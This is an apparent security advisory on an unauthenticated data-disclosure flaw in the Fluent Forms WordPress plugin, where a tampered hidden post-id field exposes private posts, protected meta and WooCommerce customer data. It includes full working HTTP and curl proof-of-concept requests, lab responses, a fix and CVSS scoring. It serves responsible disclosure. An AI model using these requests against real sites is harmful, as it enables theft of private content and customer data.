# FLUENT-FORMS-2026-01: Unauthenticated disclosure of non-public post data through the submitter-controlled `__fluent_form_embded_post_id` field

- Product: Fluent Forms – Customizable Contact Forms, Survey, Quiz, & Conversational Form Builder (https://wordpress.org/plugins/fluentform/), 800,000 active installations
- Affected: 6.2.17, the latest release on wordpress.org when checked on 2026-11-26
- CVSS 3.1: 5.3 (Medium) `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N` with the smart codes the form editor offers. 7.5 (High, `C:H`) only where an administrator typed `{embed_post.meta.<key>}` or `{embed_post.acf.<field>}` by hand (see Severity)
- CWE: CWE-639, Authorization Bypass Through User-Controlled Key (effect: CWE-200, Exposure of Sensitive Information to an Unauthorized Actor)
- Reporter: thientc (VinSOC)
- Vendor status: reported to WPManageNinja (contact_support@wpmanageninja.com) on 2026-12-01 and accepted the same day. Fluent Forms 6.2.18, 7.0.0 and 7.0.1 have been released since (7.0.1 on 2026-12-15); their changelogs do not name this issue and they have not been retested.
- CVE: pending (requested from VulDB on 2026-12-17)

## Summary

The form markup carries a hidden field, `__fluent_form_embded_post_id`, that tells the server which post the form is embedded in. The submission handler keeps that field because it is on an allowlist of internal keys, and the smart-code parser then uses the submitted value as the post id for every `{embed_post.*}` placeholder, with no check on the post's status and no capability check.

Anyone who can load the public form can change that one hidden value. If the form puts an `{embed_post.*}` smart code in a value that comes back to the submitter — the confirmation message or the custom redirect URL — the response contains data about whatever post id the attacker named.

How much comes back depends on the smart code the site used. With `{embed_post.post_title}`, which the editor's dropdown offers, an anonymous POST returns the title of any private, draft, pending or trashed post. The parser also accepts codes the dropdown does not offer. Where an administrator typed one of those by hand, the same request returned, in my lab, the status, full body and author e-mail of a **private** post, a WooCommerce order's billing e-mail, phone, address and order key (orders kept in legacy post storage or synchronised to it by compatibility mode), and an ACF field of a private post.

## Details

1. The form prints the id as a client-side field:

```php
// app/Services/FormBuilder/FormBuilder.php:191
echo "<input type='hidden' name='__fluent_form_embded_post_id' value='" . esc_attr(get_the_ID()) . "' />";
```

`esc_attr(get_the_ID())` is correct as output. The problem is that the server later believes whatever comes back.

2. The key is allowlisted, so the submission handler does not drop it:

```php
// app/Helpers/Helper.php:1707-1712
public static function getWhiteListedFields($formId)
{
    $whiteListedFields = [
        '__fluent_form_embded_post_id',
        '_fluentform_' . $formId . '_fluentformnonce',
        '_wp_http_referer',
```

```php
// app/Services/Form/SubmissionHandlerService.php:109-111
$acceptedFieldKeys = array_merge($this->fields, array_flip(Helper::getWhiteListedFields($formId)));

$this->formData = array_intersect_key($formData, $acceptedFieldKeys);
```

`array_intersect_key` keeps the key and the **submitter's** value. Nothing re-derives the id server-side.

3. The smart-code parser takes it verbatim and calls `get_post()`:

```php
// app/Services/FormBuilder/ShortCodeParser.php:335-344
protected static function getPostData($key)
{
    if (is_null(static::$store['post'])) {
        $postId = static::$store['inputs']['__fluent_form_embded_post_id'];
        static::$store['post'] = get_post($postId);
        if (is_null(static::$store['post'])) {
            return '';
        }
        static::$store['post']->permalink = get_the_permalink(static::$store['post']);
    }
```

`get_post()` returns private, draft, pending and scheduled posts to an anonymous caller — that is correct core behaviour, because core expects the caller to do its own authorization. The plugin never does: `post_status` is not consulted anywhere in this method, and `current_user_can('read_post', …)` is not called.

4. `meta.` goes straight to `get_post_meta()` with no protected-key filter:

```php
// app/Services/FormBuilder/ShortCodeParser.php:356-363
} elseif (false !== strpos($key, 'meta.')) {
    $metaKey = substr($key, strlen('meta.'));
    $postId = static::$store['post']->ID;
    $data = get_post_meta($postId, $metaKey, true);
    if (!is_array($data)) {
        return $data;
    }
    return '';
```

`is_protected_meta()` is not used, so `_`-prefixed keys — where plugins keep licence keys, API tokens and internal state — are readable.

5. Any other key is read off the post object, and only one literal is denied:

```php
// app/Services/FormBuilder/ShortCodeParser.php:376-380
if ('post_password' === $key) {
    return '';
}

return static::$store['post']->{$key};
```

That `post_password` compare is the only guard on the whole path.

6. The parsed confirmation message is returned in the HTTP response to the submitter (`SubmissionHandlerService::getReturnData()`), so the data reaches the attacker directly, not only the site's notification e-mail.

`{embed_post.author.<prop>}` goes through `isDeniedUserProperty()` (`ShortCodeParser.php:386-396`), which denies `user_pass`, `user_activation_key`, `session_tokens` and `data`, and also runs `is_protected_meta($property, 'user')`. `user_email` and `user_login` are on neither list and did come back.

## Preconditions

- Anonymous caller. The per-form submission nonce is printed in the public form markup; in the 2026-11-27 runs I sent no nonce at all and the submissions were accepted.
- The form must use at least one `{embed_post.*}` smart code in a value that is returned to the submitter: the confirmation message or the custom redirect URL. I reproduced this through the confirmation message only; the redirect-URL consumer parses the same smart codes but I did not test it separately.
  - `{embed_post.ID}`, `{embed_post.post_title}` and `{embed_post.permalink}` are offered in the form editor's smart-code dropdown (`app/Services/FormBuilder/EditorShortCode.php:20-22`), so reaching an arbitrary post's **title** needs only a documented, one-click editor action.
  - `{embed_post.post_content}`, `{embed_post.meta.<key>}`, `{embed_post.acf.<field>}` and `{embed_post.author.<prop>}` are **not** in the dropdown, although the parser supports them. The higher-impact variants therefore need an administrator to have typed a smart code the UI does not suggest, and for `meta.` the attacker gets only the keys that administrator named. This is the limit of the finding and it is what decides the severity.
  - Every shipped form template already uses `{embed_post.permalink}` in its default admin notification e-mail (`app/Models/Traits/PredefinedForms.php`), so the smart-code family is in use by default — but that output goes to the site administrator, not to the attacker, so it does not by itself make this attacker-readable.
- The plugin throttles submissions to 5 per 30 seconds per client IP (`FormValidationService::preventMaliciousAttacks()`); the sixth request in a window gets HTTP 429 `{"errors":{"restricted":["Too Many Requests."]}}`. This slows a walk over post ids to about ten a minute from one address and does not stop it. I did not try to get around the limit.
- Free plugin only. Fluent Forms Pro was not installed and is not needed.

## PoC

Setup: WordPress 7.1.5, PHP 8.3.37, Fluent Forms 6.2.17. Steps 1 to 3 were run with no other plugin; WooCommerce and ACF were added afterwards for the section that follows them. The plugin seeds form id 1 ("Contact Form Demo"). A page at `/contact/` (post id 5) contains `[fluentform id="1"]`.

As the administrator, through the ordinary form editor, the confirmation message is set to:

```
TITLE=[{embed_post.post_title}] STATUS=[{embed_post.post_status}] CONTENT=[{embed_post.post_content}] META=[{embed_post.meta._hidden_api_token}] AEMAIL=[{embed_post.author.user_email}] ALOGIN=[{embed_post.author.user_login}]
```

The victim object is synthetic: post id 7, `post_status` `private`, title `PRIVATE SECRET POST FFMARKER08`, body `Confidential body FFMARKER08-CONTENT`, author `admin` (`admin@lab.test`), post meta `_hidden_api_token = FFMARKER08-SECRET-TOKEN-ABC123`.

Everything below is sent with no cookies and no account.

1. Read the per-form nonce out of the public page:

```http
GET /contact/ HTTP/1.1
Host: <host>
```

The markup contains `<input type="hidden" id="_fluentform_1_fluentformnonce" name="_fluentform_1_fluentformnonce" value="75bdb05bf3" />` and the hidden `__fluent_form_embded_post_id` with value `5`.

2. Baseline — submit the form with the id the page itself printed:

```http
POST /wp-admin/admin-ajax.php HTTP/1.1
Host: <host>
Content-Type: application/x-www-form-urlencoded

action=fluentform_submit&form_id=1&data=names%5Bfirst_name%5D%3DA%26email%3Da%40lab.test%26subject%3Ds%26message%3Dm%26_fluentform_1_fluentformnonce%3D75bdb05bf3%26__fluent_form_embded_post_id%3D5
```

Response:

```json
{"success":true,"data":{"insert_id":13,"result":{"message":"TITLE=[Contact] STATUS=[publish] CONTENT=[[fluentform id=\"1\"]] META=[] AEMAIL=[] ALOGIN=[]","action":"hide_form"},"error":""}}
```

Only data about the public page the form is on.

3. Reproduction — the identical request with **one** field changed, `__fluent_form_embded_post_id=7`:

```http
POST /wp-admin/admin-ajax.php HTTP/1.1
Host: <host>
Content-Type: application/x-www-form-urlencoded

action=fluentform_submit&form_id=1&data=names%5Bfirst_name%5D%3DA%26email%3Da7%40lab.test%26subject%3Ds%26message%3Dm%26_fluentform_1_fluentformnonce%3D75bdb05bf3%26__fluent_form_embded_post_id%3D7
```

Response:

```json
{"success":true,"data":{"insert_id":14,"result":{"message":"TITLE=[PRIVATE SECRET POST FFMARKER08] STATUS=[private] CONTENT=[Confidential body FFMARKER08-CONTENT] META=[FFMARKER08-SECRET-TOKEN-ABC123] AEMAIL=[admin@lab.test] ALOGIN=[admin]","action":"hide_form"},"error":""}}
```

An unauthenticated caller received the title, status and full body of a private post, an arbitrary protected post meta value, and the author's e-mail address and login name. Post ids are sequential, so the whole posts table can be walked one submission at a time.

### Data stored by other plugins

Steps 1 to 3 read a meta key I made up. To check the same request against real storage I added WooCommerce 11.3.1 and Advanced Custom Fields 6.8.12 (latest on wordpress.org on 2026-11-27). The values are test data; the keys and the code that wrote them are the plugins' own (`wc_create_order()`, ACF `update_field()` on a registered text field). The confirmation message was changed to:

```
TITLE=[{embed_post.post_title}] TYPE=[{embed_post.post_type}] WCEMAIL=[{embed_post.meta._billing_email}] WCPHONE=[{embed_post.meta._billing_phone}] WCADDR=[{embed_post.meta._billing_address_1}] WCKEY=[{embed_post.meta._order_key}] ACF=[{embed_post.acf.internal_api_key}]
```

Same anonymous request as step 3, no cookies, no nonce, only the id changes:

```http
POST /wp-admin/admin-ajax.php HTTP/1.1
Host: <host>
Content-Type: application/x-www-form-urlencoded

action=fluentform_submit&form_id=1&data=names%5Bfirst_name%5D%3DA%26email%3Dr15%40lab.test%26subject%3Ds%26message%3Dm%26__fluent_form_embded_post_id%3D15
```

| `__fluent_form_embded_post_id` | Response `message` |
|---|---|
| 5 (the page itself) | `TITLE=[Contact] TYPE=[page] WCEMAIL=[] WCPHONE=[] WCADDR=[] WCKEY=[] ACF=[]` |
| 15 (WooCommerce order, status `wc-processing`) | `TITLE=[Order &ndash; November 27, 2026 @ 03:28 AM] TYPE=[shop_order] WCEMAIL=[customer-ffmarker11@lab.test] WCPHONE=[+00 000 FFMARKER11] WCADDR=[11 Marker Street FFMARKER11] WCKEY=[wc_order_QUEpkYuP0XjKa] ACF=[]` |
| 18 (private post with an ACF field) | `TITLE=[ACF private post FFMARKER12] TYPE=[post] WCEMAIL=[] WCPHONE=[] WCADDR=[] WCKEY=[] ACF=[FFMARKER12-ACF-INTERNAL-KEY]` |

All four WooCommerce keys are protected meta (`is_protected_meta()` is true for each).

Two limits from the same run:

- The order leaks only where its data is in `wp_postmeta`. Order 15 was created under WooCommerce's legacy post storage. After I switched the store to HPOS (compatibility mode off), a new order (id 19) was a `shop_order_placehold` post with no meta, and the response was empty in every slot. Order 15, which was still in `wp_postmeta` after the switch, kept leaking. Compatibility mode was tested later; see the clean install below.
- With `{embed_post.post_title}` alone the order gives `Order – <date>` and no customer data.

I did not test what the leaked order key allows on WooCommerce's own order pages.

### Clean install, editor-offered smart code only (2026-11-27)

The setup above was first written with wp-cli. I repeated all of it with HTTP requests as the logged-in administrator, and then once more on a separate clean WordPress 7.1.5 where Fluent Forms 6.2.17 and WooCommerce 11.3.1 were installed from wordpress.org through wp-admin (Plugins > Add Plugin). The installed `ShortCodeParser.php` is byte-identical to the one quoted above. On that site the confirmation message is only what the dropdown produces:

```
Thank you. Sent from: {embed_post.post_title}
```

Page id 10 ("Contact us FFMARKER20") holds the form; post id 11 ("Board minutes FFMARKER20") is private. For a logged-out visitor `/?p=11` is a 404 and `GET /?rest_route=/wp/v2/posts/11` is a 401. Then, with no cookie and no nonce:

```
curl -s http://<host>/wp-admin/admin-ajax.php \
  --data-urlencode 'action=fluentform_submit' \
  --data-urlencode 'form_id=1' \
  --data-urlencode 'data=names[first_name]=A&email=atk@lab.test&subject=s&message=m&__fluent_form_embded_post_id=11'
```

```json
{"success":true,"data":{"insert_id":10,"result":{"message":"Thank you. Sent from: Board minutes FFMARKER20","action":"hide_form"},"error":""}}
```

With `__fluent_form_embded_post_id=10` the answer is `Thank you. Sent from: Contact us FFMARKER20`. This is the 5.3 case. On the first lab site, draft, pending and trashed posts were returned the same way.

WooCommerce on the clean site, with the hand-typed message `Sent from: {embed_post.post_title} | body: {embed_post.post_content} | email: {embed_post.meta._billing_email} | phone: {embed_post.meta._billing_phone} | key: {embed_post.meta._order_key}`:

| `__fluent_form_embded_post_id` | Response `message` |
|---|---|
| 11 (private post) | `Sent from: Board minutes FFMARKER20 \| body: Private body FFMARKER20-BODY \| email:  \| phone:  \| key: ` |
| 13 (order, storage as installed: HPOS, compatibility mode off) | `Sent from:  \| body:  \| email:  \| phone:  \| key: ` |
| 14 (order created after ticking "Enable compatibility mode") | `Sent from: Order &ndash; November 27, 2026 @ 06:30 AM \| body:  \| email: customer-ffmarker21@lab.test \| phone: +00 000 FFMARKER21 \| key: wc_order_9H9fDreMg9Nxw` |

So a new WooCommerce store on default storage does not expose orders this way. A store with compatibility mode on, or one still on legacy post storage, does.

Controls:

- The target does **not** have to be private. With the message `PROT=[{embed_post.meta._hidden_api_token}] PUB=[{embed_post.meta.public_note}]` and protected meta set on the ordinary **published** page (id 5), the anonymous response was `PROT=[FFMARKER10-PUBLIC-POST-PROTECTED-META] PUB=[FFMARKER10-PUBLIC-OK]`. Any post meta of any post is readable; the private-post case is just the most vivid one.
- `{embed_post.author.user_pass}` and `{embed_post.author._2fa_recovery_codes}` returned empty — `isDeniedUserProperty()` holds for this release.
- No write effect was observed: the submission stores an ordinary entry and nothing about the named post changes.

## Impact

On a form that uses `{embed_post.post_title}` in its confirmation message, which is a one-click choice in the editor, an unauthenticated attacker can read the title of any post id on the site, of any post type and any status, including `private`, `draft`, `pending` and `future`.

On a form where an administrator typed one of the codes the dropdown does not offer, the attacker can also read, for any post id:

- `post_status` and the full `post_content` (`{embed_post.post_status}`, `{embed_post.post_content}`);
- the post meta keys named in the message, protected `_`-prefixed keys included (`{embed_post.meta.<key>}`), and ACF fields (`{embed_post.acf.<field>}`);
- the post author's `user_email` and `user_login` (`{embed_post.author.<prop>}`).

The meta case does not need the target to be unpublished, and it is not limited to Fluent Forms' own data: in the lab it returned a WooCommerce customer's billing e-mail, phone, address and order key from a legacy-storage order, and an ACF field from a private post. The vendor's own comment above `isDeniedUserProperty()` describes user meta as "where plugins keep 2FA secrets and tokens under protected (underscore) keys" and filters those keys for users; the post side has no such filter.

The attack is the same on every site: one hidden field in one request. What varies is which smart code the administrator put in the confirmation message.

## Suggested fix

In `ShortCodeParser::getPostData()`:

1. Resolve the embedding post server-side where possible, or verify that the submitted id is a post that actually renders this form, instead of trusting the returned hidden field.
2. Before returning anything, require the post to be readable by the caller: `'publish' === get_post_status($postId)` or `current_user_can('read_post', $postId)`.
3. Pass `meta.` keys through `is_protected_meta($metaKey, 'post')` and refuse protected ones.
4. Keep the `post_password` block and extend the deny-list to `post_content` for non-public posts.

I tested this in the lab. With these two hunks in place:

| Build | `__fluent_form_embded_post_id` | Response |
|---|---|---|
| 6.2.17 | 5 (honest) | `TITLE=[Contact] STATUS=[publish] CONTENT=[[fluentform id="1"]] META=[] AEMAIL=[] ALOGIN=[]` |
| 6.2.17 | 7 (private post) | `TITLE=[PRIVATE SECRET POST FFMARKER08] STATUS=[private] CONTENT=[Confidential body FFMARKER08-CONTENT] META=[FFMARKER08-SECRET-TOKEN-ABC123] AEMAIL=[admin@lab.test] ALOGIN=[admin]` |
| patched | 5 (honest) | unchanged — the feature still works |
| patched | 7 (private post) | `TITLE=[] STATUS=[] CONTENT=[] META=[] AEMAIL=[] ALOGIN=[]` — blocked |

And for the protected-meta hunk on the published page: `PROT=[] PUB=[FFMARKER10-PUBLIC-OK]`, so a non-protected meta key still resolves. With the WooCommerce and ACF message, the patched build returned every slot empty for ids 15 and 18 and left id 5 unchanged; after reverting to 6.2.17 both leaked again. The fix is targeted and does not break the smart code.

## Affected versions

- Tested and affected: Fluent Forms 6.2.17 (wordpress.org release, downloaded 2026-11-26, zip sha256 `e5dda0290afa0232758017ce63c63c76a57c6f000a0861eb43772a88a39909bc`).
- Earlier releases were not checked. The code path is long-standing, so earlier versions are likely affected, but I am not claiming a range I did not test.
- Fixed in: no fixed release known. Later releases (6.2.18, 7.0.0, 7.0.1) were not retested.

Tested on a local WordPress lab with test accounts and synthetic data only; no live site was tested.

## Severity

CVSS 3.1 base score **5.3** (Medium): `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N`. This is the score for what the form editor itself makes reachable: a form whose confirmation message uses `{embed_post.post_title}`.

- **AV:N** A single HTTP POST to `/wp-admin/admin-ajax.php`.
- **AC:L** The attacker edits one hidden field of a public form. Post ids are sequential, so there is nothing to guess, and there is no race or timing window.
- **PR:N** No account, and no nonce was needed in the lab.
- **UI:N** No victim action; the attacker drives the whole request.
- **S:U** The effect stays inside the WordPress site's own security scope.
- **C:L** Titles of private, draft, pending and scheduled posts, read across the whole site by walking ids.
- **I:N / A:N** No write path and no availability effect were demonstrated.

Conditional case, **7.5** (High): `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N`. It applies only to a site where an administrator typed `{embed_post.meta.<key>}`, `{embed_post.acf.<field>}` or `{embed_post.post_content}` into a value returned to the submitter. The editor does not suggest these codes, and I have no data on how many sites use them. On such a site the request returns non-public post bodies and the named meta values, which in the lab included WooCommerce customer data.

In both cases I score the site's configuration as a precondition and not as attack complexity: once the smart code is present the attacker has nothing to overcome in the request. A reviewer who counts "the site must have put this smart code in the confirmation message" as attack complexity would score AC:H, which gives 3.7 for the first case and 5.9 for the second. I would not argue with that reading.

CWE-639 (Authorization Bypass Through User-Controlled Key), with CWE-200 (Exposure of Sensitive Information to an Unauthorized Actor) as the effect.

## Related advisories

CVE-2026-17567 (Fluent Forms <= 6.2.8, "Unauthenticated Sensitive Information Exposure", fixed in 6.2.9) is a different issue: per the public Wordfence and Patchstack entries it is an IDOR on the payment receipt `transaction` parameter. It does not involve `__fluent_form_embded_post_id` or the smart-code parser, and the code described here is present in 6.2.17. I compared the public descriptions only, not the 6.2.9 diff.

## Credit

thientc (VinSOC)
